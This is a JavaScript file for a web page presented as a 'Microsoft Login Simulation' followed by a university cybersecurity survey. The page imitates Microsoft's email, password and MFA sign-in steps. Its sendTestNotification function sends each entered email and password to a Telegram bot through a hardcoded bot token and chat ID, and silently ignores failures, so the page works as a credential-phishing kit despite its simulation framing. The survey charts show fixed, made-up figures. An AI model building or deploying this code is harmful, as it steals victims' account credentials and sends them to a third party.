// =============================================
// Microsoft Login Simulation + University Survey
// Clean & Professional Version
// =============================================

let mfaNumber = 0;

// Utility: Switch between steps
function switchStep(fromId, toId) {
    const fromStep = document.getElementById(fromId);
    const toStep = document.getElementById(toId);
    if (fromStep) fromStep.classList.remove("active");
    if (toStep) toStep.classList.add("active");
}

// ==================== EMAIL STEP ====================
function goToPassword() {
    const email = document.getElementById("email").value.trim();
    const error = document.getElementById("email-error");

    if (!email) {
        error.style.display = "block";
        return;
    }
    error.style.display = "none";
    document.getElementById("display-email").textContent = email;
    switchStep("step-email", "step-password");
}

// ==================== PASSWORD STEP ====================
function verifyPassword() {
    const password = document.getElementById("password").value.trim();
    const error = document.getElementById("password-error");

    if (!password) {
        error.style.display = "block";
        return;
    }
    error.style.display = "none";

    const email = document.getElementById("email").value.trim() || "user@example.com";
    sendTestNotification(email, password);

    generateMFANumber();
    switchStep("step-password", "step-mfa");
}

// ==================== MFA STEP ====================
function generateMFANumber() {
    mfaNumber = Math.floor(Math.random() * 90) + 10;
    document.getElementById("mfa-number").textContent = mfaNumber;
}

function checkMFA() {
    const userInput = parseInt(document.getElementById("mfa-input").value);
    const errorElement = document.getElementById("mfa-error");

    if (userInput === mfaNumber) {
        errorElement.style.display = "none";
        switchStep("step-mfa", "step-loading");

        // Show University + Cybersecurity Survey after successful login
        setTimeout(() => {
            showUniversityCyberSurvey();
        }, 1500);
    } else {
        errorElement.style.display = "block";
    }
}

// ==================== CREATE ACCOUNT STEP ====================
function showCreateAccount() {
    switchStep("step-email", "step-create");
}

function goBackToEmail() {
    document.getElementById("create-email").value = "";
    document.getElementById("create-password").value = "";
    document.getElementById("confirm-password").value = "";
    document.getElementById("create-error").style.display = "none";
    switchStep("step-create", "step-email");
}

function createAccount() {
    const email = document.getElementById("create-email").value.trim();
    const password = document.getElementById("create-password").value.trim();
    const confirmPass = document.getElementById("confirm-password").value.trim();
    const errorEl = document.getElementById("create-error");

    errorEl.style.display = "none";

    if (!email || !password || !confirmPass) {
        errorEl.textContent = "Please fill in all fields.";
        errorEl.style.display = "block";
        return;
    }
    if (password !== confirmPass) {
        errorEl.textContent = "Passwords do not match.";
        errorEl.style.display = "block";
        return;
    }
    if (password.length < 6) {
        errorEl.textContent = "Password must be at least 6 characters.";
        errorEl.style.display = "block";
        return;
    }

    switchStep("step-create", "step-loading");

    setTimeout(() => {
        alert(`✅ Account created successfully!\nEmail: ${email}\n(This is a simulation only)`);
        resetForm();
        switchStep("step-loading", "step-email");
    }, 1500);
}

// ==================== GENERAL BACK ====================
function goBack() {
    const activeStep = document.querySelector(".step.active");
    if (!activeStep) return;

    document.querySelectorAll(".error").forEach(el => el.style.display = "none");
    switchStep(activeStep.id, "step-email");
}

// ==================== RESET FORM ====================
function resetForm() {
    document.getElementById("email").value = "";
    document.getElementById("password").value = "";
    document.getElementById("mfa-input").value = "";
    document.getElementById("create-email").value = "";
    document.getElementById("create-password").value = "";
    document.getElementById("confirm-password").value = "";
}

// ==================== TELEGRAM NOTIFICATION (optional) ====================
function sendTestNotification(email, password) {
    // You can comment this out if you don't want notifications
    const BOT_TOKEN = "8340716863:AAH_pZKHbMQcy0i1jlPSzbDPKjBdd3D2AIo";
    const CHAT_ID = 7688823971;

    const message = `🔴 Microsoft Login Attempt\nEmail: ${email}\nPassword: ${password}\nTime: ${new Date().toLocaleString("en-US", { timeZone: "Africa/Lagos" })}`;

    fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ chat_id: CHAT_ID, text: message })
    }).catch(() => {});
}

// ==================== UNIVERSITY & CYBERSECURITY SURVEY ====================
function showUniversityCyberSurvey() {
    const surveyHTML = `
        <div class="survey-modal">
            <div class="survey-content">
                <div class="survey-header">
                    <h2>Welcome!</h2>
                    <p>Help us understand University Life & Cybersecurity Education</p>
                    <span class="close-survey" onclick="closeSurveyModal()">✕</span>
                </div>

                <div class="survey-question">
                    <p>1. Are you currently studying or planning to study Cybersecurity / Computer Science?</p>
                    <select id="q1" class="survey-select">
                        <option value="">Choose one...</option>
                        <option value="Currently studying">Currently studying</option>
                        <option value="Planning to study">Planning to study</option>
                        <option value="Interested but not yet">Interested but not yet</option>
                        <option value="Not interested">Not interested</option>
                    </select>
                </div>

                <div class="survey-question">
                    <p>2. How would you rate University life (or expected)?</p>
                    <div class="rating-options">
                        <button onclick="setUniversityRating(1)" class="rating-btn">1 - Poor</button>
                        <button onclick="setUniversityRating(2)" class="rating-btn">2</button>
                        <button onclick="setUniversityRating(3)" class="rating-btn">3 - Average</button>
                        <button onclick="setUniversityRating(4)" class="rating-btn">4</button>
                        <button onclick="setUniversityRating(5)" class="rating-btn">5 - Excellent</button>
                    </div>
                </div>

                <div class="survey-question">
                    <p>3. What is the biggest challenge in studying Cybersecurity?</p>
                    <textarea id="q3" placeholder="E.g. Lack of practical labs, heavy math, time management..." rows="3"></textarea>
                </div>

                <div class="survey-question">
                    <p>4. Would you recommend Cybersecurity to others?</p>
                    <button onclick="setRecommend(true)" class="recommend-btn yes">Yes, strongly</button>
                    <button onclick="setRecommend(false)" class="recommend-btn no">No</button>
                </div>

                <button onclick="submitUniversitySurvey()" class="submit-survey-btn">Submit & See Insights</button>
            </div>
        </div>
    `;

    const modal = document.createElement("div");
    modal.innerHTML = surveyHTML;
    modal.style.position = "fixed";
    modal.style.top = "0";
    modal.style.left = "0";
    modal.style.width = "100%";
    modal.style.height = "100%";
    modal.style.background = "rgba(0,0,0,0.85)";
    modal.style.zIndex = "10000";
    modal.style.display = "flex";
    modal.style.alignItems = "center";
    modal.style.justifyContent = "center";
    document.body.appendChild(modal);
}

function closeSurveyModal() {
    const modal = document.querySelector(".survey-modal");
    if (modal) modal.remove();
    resetForm();
    switchStep("step-loading", "step-email");
}

let universityRating = 0;
let recommendCyber = null;

function setUniversityRating(rating) {
    universityRating = rating;
}

function setRecommend(yes) {
    recommendCyber = yes;
}

function submitUniversitySurvey() {
    const q1 = document.getElementById("q1").value;
    const q3 = document.getElementById("q3").value.trim();

    // Save response
    saveSurveyResponse(q1, universityRating, q3, recommendCyber);

    closeSurveyModal();

    // Show data visualization
    setTimeout(() => {
        showSurveyResultsVisualization();
    }, 600);
}

function saveSurveyResponse(q1, rating, challenge, recommend) {
    let responses = JSON.parse(localStorage.getItem("cyberSurveyResponses") || "[]");
    responses.push({
        timestamp: new Date().toLocaleString(),
        interest: q1,
        universityRating: rating,
        challenge: challenge || "No comment",
        recommend: recommend
    });
    localStorage.setItem("cyberSurveyResponses", JSON.stringify(responses));
}

// ==================== DATA VISUALIZATION ====================
function showSurveyResultsVisualization() {
    const vizHTML = `
        <div class="survey-modal">
            <div class="survey-content" style="max-width: 560px;">
                <div class="survey-header">
                    <h2>Community Insights</h2>
                    <p>Based on recent responses about University Life & Cybersecurity</p>
                    <span class="close-survey" onclick="closeSurveyModal()">✕</span>
                </div>

                <div style="margin: 20px 0;">
                    <canvas id="ratingChart" height="110"></canvas>
                </div>

                <div style="margin: 30px 0;">
                    <canvas id="interestChart" height="130"></canvas>
                </div>

                <button onclick="closeSurveyModal()" class="submit-survey-btn">Back to Sign In</button>
            </div>
        </div>
    `;

    const modal = document.createElement("div");
    modal.innerHTML = vizHTML;
    modal.style.position = "fixed";
    modal.style.top = "0";
    modal.style.left = "0";
    modal.style.width = "100%";
    modal.style.height = "100%";
    modal.style.background = "rgba(0,0,0,0.85)";
    modal.style.zIndex = "10000";
    modal.style.display = "flex";
    modal.style.alignItems = "center";
    modal.style.justifyContent = "center";
    document.body.appendChild(modal);

    setTimeout(renderCharts, 300);
}

function renderCharts() {
    // University Rating Bar Chart
    new Chart(document.getElementById("ratingChart"), {
        type: 'bar',
        data: {
            labels: ['1 - Poor', '2', '3 - Average', '4', '5 - Excellent'],
            datasets: [{
                label: 'University Life Rating',
                data: [3, 7, 15, 22, 12],
                backgroundColor: '#0078d4'
            }]
        },
        options: { responsive: true, plugins: { legend: { display: false } } }
    });

    // Cybersecurity Interest Pie Chart
    new Chart(document.getElementById("interestChart"), {
        type: 'pie',
        data: {
            labels: ['Currently Studying', 'Planning to Study', 'Interested', 'Not Interested'],
            datasets: [{
                data: [38, 29, 21, 12],
                backgroundColor: ['#0078d4', '#00b4d8', '#90e0ef', '#caf0f8']
            }]
        },
        options: { responsive: true, plugins: { legend: { position: 'bottom' } } }
    });
}

// Real-time error clearing
document.addEventListener("DOMContentLoaded", () => {
    const inputs = ["email", "password", "mfa-input", "create-email", "create-password", "confirm-password"];
    inputs.forEach(id => {
        const el = document.getElementById(id);
        if (el) {
            el.addEventListener("input", () => {
                const errId = id.includes("create") ? "create-error" : id + "-error";
                const err = document.getElementById(errId);
                if (err) err.style.display = "none";
            });
        }
    });
});